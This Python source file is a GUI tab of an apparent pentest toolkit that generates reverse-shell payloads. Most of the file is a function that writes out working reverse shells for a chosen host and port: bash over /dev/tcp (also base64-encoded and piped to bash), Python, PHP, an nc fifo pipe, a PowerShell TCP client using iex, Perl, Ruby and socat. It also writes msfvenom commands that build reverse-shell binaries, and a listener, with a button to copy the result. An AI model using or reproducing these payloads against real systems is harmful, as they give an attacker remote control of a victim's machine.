"""Reverse shell / payload generator."""

import base64
from tkinter import ttk

from utils import BaseTab

SHELLS = [
    "bash",
    "bash-base64",
    "python",
    "php",
    "nc-fifo",
    "powershell",
    "perl",
    "ruby",
    "socat",
    "msfvenom",
]


def build(shell: str, lhost: str, lport: str) -> str:
    p = lport
    h = lhost
    if shell == "bash":
        return f"bash -i >& /dev/tcp/{h}/{p} 0>&1"
    if shell == "bash-base64":
        raw = f"bash -i >& /dev/tcp/{h}/{p} 0>&1"
        enc = base64.b64encode(raw.encode()).decode()
        return f"echo {enc} | base64 -d | bash"
    if shell == "python":
        return (
            "python3 -c 'import socket,os,pty;"
            f"s=socket.socket();s.connect((\"{h}\",{p}));"
            "[os.dup2(s.fileno(),f) for f in (0,1,2)];"
            "pty.spawn(\"/bin/bash\")'"
        )
    if shell == "php":
        return f"php -r '$s=fsockopen(\"{h}\",{p});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
    if shell == "nc-fifo":
        return (
            f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|"
            f"nc {h} {p} >/tmp/f"
        )
    if shell == "powershell":
        return (
            f"$c=New-Object Net.Sockets.TCPClient('{h}',{p});"
            "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
            "while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
            "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
            "$r=(iex $d 2>&1|Out-String);"
            "$r2=$r+'PS '+(pwd).Path+'> ';"
            "$sb=([text.encoding]::ASCII).GetBytes($r2);"
            "$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
        )
    if shell == "perl":
        return (
            f"perl -e 'use Socket;$i=\"{h}\";$p={p};"
            "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
            "if(connect(S,sockaddr_in($p,inet_aton($i)))){"
            "open(STDIN,\">&S\");open(STDOUT,\">&S\");"
            "open(STDERR,\">&S\");exec(\"/bin/sh -i\");}'"
        )
    if shell == "ruby":
        return (
            f"ruby -rsocket -e 'f=TCPSocket.open(\"{h}\",{p}).to_i;"
            "exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'"
        )
    if shell == "socat":
        return f"socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{h}:{p}"
    if shell == "msfvenom":
        return (
            f"# linux x64\nmsfvenom -p linux/x64/shell_reverse_tcp "
            f"LHOST={h} LPORT={p} -f elf -o shell.elf\n\n"
            f"# windows x64\nmsfvenom -p windows/x64/shell_reverse_tcp "
            f"LHOST={h} LPORT={p} -f exe -o shell.exe\n\n"
            f"# listener\nnc -lvnp {p}"
        )
    return ""


class PayloadTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "Payloads",
                         "Generate reverse-shell one-liners for many platforms, "
                         "plus msfvenom commands. Pick a shell, set LHOST/LPORT, copy.")
        self.add_input(14)
        self.input.insert("1.0", "# generated payload appears here")

        self.shell = ttk.Combobox(self.controls, values=SHELLS, width=14, state="readonly")
        self.shell.set("bash")
        self.shell.pack(side="left", padx=(0, 6))

        self.label("LHOST")
        self.lhost = self.entry(16)
        self.lhost.insert(0, "10.10.14.5")
        self.label("LPORT")
        self.lport = self.entry(6)
        self.lport.insert(0, "4444")

        self.button("Generate", self.do_generate)
        self.button("Copy", self.do_copy)
        self.button("Clear", self.clear)

        self.log("[payloads] pick a shell, set LHOST/LPORT, generate.")

    def do_generate(self):
        h = self.lhost.get().strip()
        p = self.lport.get().strip()
        if not h or not p.isdigit():
            self.log("[!] need a valid LHOST and numeric LPORT")
            return
        payload = build(self.shell.get(), h, p)
        self.input.delete("1.0", "end")
        self.input.insert("1.0", payload)
        self.log(f"[+] generated {self.shell.get()} payload for {h}:{p}")

    def do_copy(self):
        self.clipboard_clear()
        self.clipboard_append(self.get_input())
        self.log("[+] payload copied to clipboard")
